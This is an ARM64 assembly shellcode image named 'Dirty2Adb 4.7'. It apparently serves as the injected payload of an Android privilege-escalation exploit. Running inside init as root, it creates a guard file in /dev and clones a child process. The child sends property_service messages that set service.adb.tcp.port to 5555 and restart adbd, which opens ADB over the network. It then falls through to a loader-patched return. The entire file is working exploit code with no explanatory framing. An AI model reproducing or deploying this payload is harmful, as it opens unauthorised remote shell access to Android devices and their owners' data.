// Dirty2Adb 4.7 toggle shellcode image (448 bytes, loaded at image base)
// guard_path: created once per run (O_CREAT|O_EXCL)
// other_guard: removed after successful property messages so the opposite
//              action can run again without rebooting.
.section .image,"aw"
.global _start

.org 0x00
guard_path:
    .asciz "/dev/xo"

.org 0x08
sockaddr_prop:
    .short  1
    .asciz  "/dev/socket/property_service"
    .zero   1

.org 0x28
prop_msg1:
    .byte   0x01,0x00,0x02,0x00
    .word   0x14
    .ascii  "service.adb.tcp.port"
    .word   0x04
    .ascii  "5555"

.org 0x4c
prop_msg2:
    .byte   0x01,0x00,0x02,0x00
    .word   0x0b
    .ascii  "ctl.restart"
    .word   0x04
    .ascii  "adbd"

.org 0x67
other_guard:
    .asciz "/dev/xc"

.org 0x70
_start:
    stp     x0, x1, [sp, #-16]!
    stp     x2, x3, [sp, #-16]!
    stp     x4, x5, [sp, #-16]!
    stp     x6, x7, [sp, #-16]!
    stp     x8, x9, [sp, #-16]!
    str     x30, [sp, #-16]!

    // Only uid 0 in init main thread (tid 1)
    mov     x8, #174            // getuid
    svc     #0
    cbnz    w0, 9f
    mov     x8, #178            // gettid
    svc     #0
    cmp     w0, #1
    b.ne    9f

    // Create guard file once per run
    mov     x0, #-100           // AT_FDCWD
    adr     x1, guard_path
    mov     x2, #0xc1           // O_WRONLY|O_CREAT|O_EXCL
    mov     x3, xzr
    mov     x8, #56             // openat
    svc     #0
    tbnz    w0, #31, 9f

    // clone(SIGCHLD-like) child to talk to property_service
    sub     sp, sp, #0x10
    mov     x8, #178
    svc     #0
    str     w0, [sp, #8]
    add     x4, sp, #8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    mov     x0, #0x11
    movk    x0, #0x120, lsl #16
    mov     x8, #220            // clone
    svc     #0
    str     w0, [sp, #8]
    add     sp, sp, #0x10
    cbnz    w0, 9f

    // Child: send property messages
    adr     x1, prop_msg1
    mov     x2, #0x24
    bl      send_prop
    adr     x1, prop_msg2
    mov     x2, #0x1b
    bl      send_prop

    // Allow the opposite action to run again without reboot
    mov     x0, #-100           // AT_FDCWD
    adr     x1, other_guard
    mov     x2, xzr
    mov     x8, #35             // unlinkat
    svc     #0

    mov     x8, #93             // exit
    svc     #0

send_prop:
    stp     x29, x30, [sp, #-16]!
    mov     x29, sp
    mov     x20, x1
    mov     x21, x2
    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #198            // socket
    svc     #0
    tbnz    w0, #31, 8f
    mov     x19, x0
    mov     x0, x19
    adr     x1, sockaddr_prop
    mov     x2, #0x1f
    mov     x8, #203            // connect
    svc     #0
    tbnz    w0, #31, 7f
    mov     x0, x19
    mov     x1, x20
    mov     x2, x21
    mov     x8, #64             // write
    svc     #0
7:
    mov     x0, x19
    mov     x8, #57             // close
    svc     #0
8:
    ldp     x29, x30, [sp], #16
    ret

9:
    ldr     x30, [sp], #16
    ldp     x8, x9, [sp], #16
    ldp     x6, x7, [sp], #16
    ldp     x4, x5, [sp], #16
    ldp     x2, x3, [sp], #16
    ldp     x0, x1, [sp], #16
    nop
    // fall through to image offset 0x1b8 (patched by loader)

.org 0x1b8
    .space  8
